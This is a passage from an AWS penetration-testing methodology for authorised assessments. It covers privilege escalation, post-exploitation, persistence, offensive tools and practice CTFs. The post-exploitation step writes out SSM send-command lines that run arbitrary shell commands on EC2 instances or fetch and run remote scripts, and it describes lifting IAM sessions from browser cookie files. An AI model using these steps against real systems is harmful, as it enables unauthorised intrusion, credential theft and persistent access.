    + Evaluate exposed federated authentication configurations.
    + Once you gain access to AWS credentials:
      + Validate the obtained AWS credentials.
      + Identify the AWS account and IAM identity associated with the credentials.
      + Determine the initial permissions associated with the compromised identity.
    + ...

  - **STEP 3 - Privilege Escalation**
    > Objective: Identify whether the initially compromised AWS identity can obtain additional privileges.
    + Discover privilege escalation paths across multiple AWS services with tools like:
      + [HEIMDALL](https://github.com/DenizParlak/heimdall)
      + [CloudPEASS](https://github.com/peass-ng/CloudPEASS)
    + IAM privilege escalation paths: Review permissions involving IAM policy modification, role management, and permission boundaries.
    + Look for excessive iam:PassRole permissions.
    + Look for overly permissive IAM policies.
    + Look for insecure AssumeRole trust policies.
    + Evaluate privilege escalation through Lambda execution roles.
    + Assess EC2 instance profile permissions.
    + Review ECS task role permissions.
    + Assess EKS IAM integration and workload identities.
    + Identify cross-account privilege escalation opportunities (only for accounts in the scope of the pentest).
    + Look for excessive KMS permissions.
    + ...
    
  - **STEP 4 - Post-Exploitation**
    > Objective: Assess the impact of the compromised AWS identity by identifying and safely exploiting security misconfigurations, excessive permissions, and vulnerabilities to demonstrate the potential risks, resource access, and business impact.
    + Compute and infrastructure access
      + Abuse EC2 permissions to access instances and assess the sensitive information they host.
      + Abuse AWS Systems Manager (Send Command) to assess OS-level command execution capabilities on EC2 instances.
        - Run OS commands on EC2 VMs with 'Send Command'
          - After achieving privilege escalation, you may attempt to execute OS‑level commands and access EC2 VM instances along with the data they host.  
           ```
           Example 1
           ----------
           ✓ Send arbitrary shell commands to EC2 instances from the AWS CLI via the following:
           
             aws ssm send-command \
             --instance-ids "i-00000000000000000" \
             --document-name "AWS-RunShellScript"
             --parameters commands="*shell commands here*"
           
           ✓ If you would like to retrieve the output, make a note of the CommandId returned to you in the Send Command call.  
             After a short period of time (to let the command run) you can use this Id to lookup the results.
             You can do this with the following:
           
             aws ssm list-command-invocations \
             --command-id "command_id_guid" \
             --details
           ```
           ```
           Example 2 
           ----------
           ✓ It downloads from remote locations scripts and executes them. It supports S3 Buckets and GitHub repositories.
             It works for both UNIX and Windows machines.
     
             aws ssm send-command --document-name "AWS-RunRemoteScript" \
             --instance-id i-06ae9883fe6e5d721 \
             --parameters '{"sourceType":["S3"], "sourceInfo":["{\"path\":\"s3://my-bucket/script.sh\"}"]}'
           ```
      + Abuse EC2 instance profile permissions to access to additional AWS resources.
      + Abuse Lambda execution roles to access to resources and services available to serverless workloads.
      + Abuse ECS task permissions to access to containerized workloads and associated AWS resources.
      + Abuse EKS permissions to assess access to Kubernetes clusters, workloads, and associated resources.
      + Access EC2 user data to identify exposed credentials, configuration files, and sensitive information.
    + Container and registry exploitation
      + Abuse Amazon ECR permissions to access container repositories and assess exposure of container images.
      + Access container images to identify embedded credentials, API keys, and sensitive configuration.
      + Abuse ECS task definitions to assess exposure of environment variables, secrets references, and execution roles.
      + Abuse container workload permissions to assess access to additional AWS resources.
    + Secrets and sensitive information exposure
      + Abuse AWS Secrets Manager permissions to assess access to stored credentials, API keys, and database secrets.
      + Abuse SSM Parameter Store permissions to sensitive application configuration and stored parameters.
      + Abuse S3 permissions to access sensitive files, backups, application data, and configuration files.
      + Abuse EBS snapshot permissions to assess access to potentially sensitive disk data.
      + Abuse RDS permissions to assess database access and sensitive information.
      + Abuse DynamoDB permissions to assess access to application data and database records.
      + Abuse KMS permissions to assess access to encryption keys and the potential impact on protected data.
    + Network and internal infrastructure
      + Abuse VPC connectivity to assess access to internal workloads and network segments.
      + Abuse security group permissions to identify opportunities for unauthorized network access.
      + Abuse VPC peering configurations to assess access to resources across interconnected VPCs.
      + Abuse Transit Gateway connectivity to assess access to resources across connected AWS environments.
      + Abuse VPC endpoint permissions to assess access to internal AWS services.
      + Abuse load balancer configurations to assess access to exposed applications and backend services.
      + Abuse Route 53 permissions to assess unauthorized DNS configuration changes.
    + Cross-account access and data exposure
      + Abuse cross-account resource permissions to assess access to resources belonging to other AWS accounts in the scope of the pentest.
      + Abuse accessible IAM roles to assess the reach of the compromised identity across in-scope AWS accounts in the scope of the pentest.
      + Access sensitive business data to evaluate the potential impact of compromised AWS credentials.
      + Assess data modification and deletion permissions to identify potential integrity and availability impacts.
      + Assess cross-region resource access to identify additional data exposure risks.
      + Assess encryption boundaries to determine whether accessible KMS permissions undermine data confidentiality.
    + Abuse insecure AssumeRole trust policies for lateral movement and privilege escalation.
    + Abuse insecure/overly permissive IAM policies to get full take over of the AWS account.
    + Get IAM credentials from a console session
      + When performing a penetration test or red team assessment, it is not uncommon to gain access to a developer's machine.
        This presents an opportunity for you to jump into AWS infrastructure via credentials on the system.
        For a myriad of reasons you may not have access to credentials in the .aws folder, but instead have access to their browser's session cookies (for example via cookies.sqlite in FireFox).
    + ...
  - **STEP 5 - Persistence**
    > Objective: Evaluate whether an attacker could maintain unauthorized access to the AWS environment.
    + Numerous persistence techniques exist:
      + Establish persistence using 'iam:CreateAccessKey', 'iam:CreateLoginProfile', 'iam:UpdateAssumeRolePolicy', etc.
      + Establish persistence using a Lambda function
      + ...

────────────────────────────────

#### 3.3. LIST OF AWS PENTEST TOOLS

| Tools | Description |
| --- | --- |
| [PACU](https://github.com/RhinoSecurityLabs/pacu) | The AWS exploitation framework, designed for testing the security of Amazon Web Services environments. |
| [Cloud_enum](https://github.com/initstring/cloud_enum) | Multi-cloud OSINT tool. Enumerate public resources in AWS, Azure, and Google Cloud. |
| [CloudFox](https://github.com/BishopFox/CloudFox/) | Automating situational awareness for cloud penetration tests. |
| [S3Scanner](https://github.com/sa7mon/S3Scanner) | Scan for misconfigured S3 buckets across S3-compatible APIs. |
| [S3_objects_check](https://github.com/nccgroup/s3_objects_check) | Whitebox evaluation of effective S3 object permissions, to identify publicly accessible files.|
| [CloudPEASS](https://github.com/peass-ng/CloudPEASS) | Multi-Cloud Privilege Escalation Awesome Script Suite - AWSPEAS is your ultimate tool for enumerating AWS permissions and uncovering potential privilege escalation paths and other attack vectors—all while leaving your target environment unchanged. It leverages multiple techniques to gather, simulate, and even infer permissions, giving you deep insights into the security posture of your AWS setup.Whitebox evaluation of effective S3 object permissions, to identify publicly accessible files.|
| [HEIMDALL](https://github.com/DenizParlak/heimdall) | AWS security scanner that discovers privilege escalation paths across 10+ AWS services (EC2, RDS, S3, Lambda, KMS, Secrets Manager, STS, SNS, SQS, DynamoDB). |
| [Enumerate-IAM](https://github.com/andresriancho/enumerate-iam) | Enumerate the permissions associated with AWS credential set. |
| [IAMActionHunter](https://github.com/RhinoSecurityLabs/IAMActionHunter) | An AWS IAM policy statement parser and query tool. |
| [AWS IAM Privilege Escalation](https://github.com/RhinoSecurityLabs/AWS-IAM-Privilege-Escalation) | AWS IAM Privilege Escalation Methods |
| [Orca-Security - Iam-ape](https://github.com/orcasecurity/orca-toolbox/tree/main/iam-ape) | APE takes all of your AWS IAM policies attached to a User, Group, or Role object, and presents you with a single policy, summarizing all of their actual permissions. Taking into account permissions, denials, inherited permissions and permission boundaries! |
| [Stratus Red Team](https://github.com/DataDog/stratus-red-team) | It is "Atomic Red Team™" for the cloud, allowing to emulate offensive attack techniques in a granular and self-contained manner. |
| [EC2StepShell](https://github.com/saw-your-packet/EC2StepShell) | It is an AWS post-exploitation tool for getting high privileges reverse shells in public or private EC2 instances. |

────────────────────────────────

#### 3.4. LIST OF AWS CLOUD PENTESTING AND SECURTY CTFS

| LAB or CTF | Description |
| --- | --- |
| [FLAWS CTF](http://flaws.cloud) | This challenge comprises a series of 6 levels designed to teach some common security mistakes made when using Amazon Web Services (AWS) |
| [FLAWS 2 CTF](http://flaws2.cloud) | This challenge has two paths : Attacker and Defender! In the Attacker path, you’ll exploit your way through misconfigurations in serverless (Lambda) and containers (ECS Fargate). In the Defender path, that target is now viewed as the victim and you’ll work as an incident responder for that same app, understanding how an attack happened. You’ll get access to logs of a previous successful attack. As a Defender you’ll learn the power of jq in analyzing logs, and instructions on how to set up Athena in your own environment. |
| [AWSGoat](https://github.com/ine-labs/AWSGoat) | AWSGoat : A Damn Vulnerable AWS Infrastructure |
| [Big IAM Challenge by Wiz](https://bigiamchallenge.com/challenge/1)  | Test Your Cloud Security Skills |
| [iam-vulnerable](https://github.com/BishopFox/iam-vulnerable) | Use Terraform to create your own vulnerable by design AWS IAM privilege escalation playground |
| [cloudhuntinggames](https://www.cloudhuntinggames.com) | The Cloud Hunting Games CTF: Test Your Cloud IR Skills |
| [cloudbreachsim](https://cloudbreachsim.senayakut.com/) | Your interactive cloud security simulation environment. Select a scenario to visualize attack paths, understand vulnerabilities, and learn how to defend your infrastructure. |

   
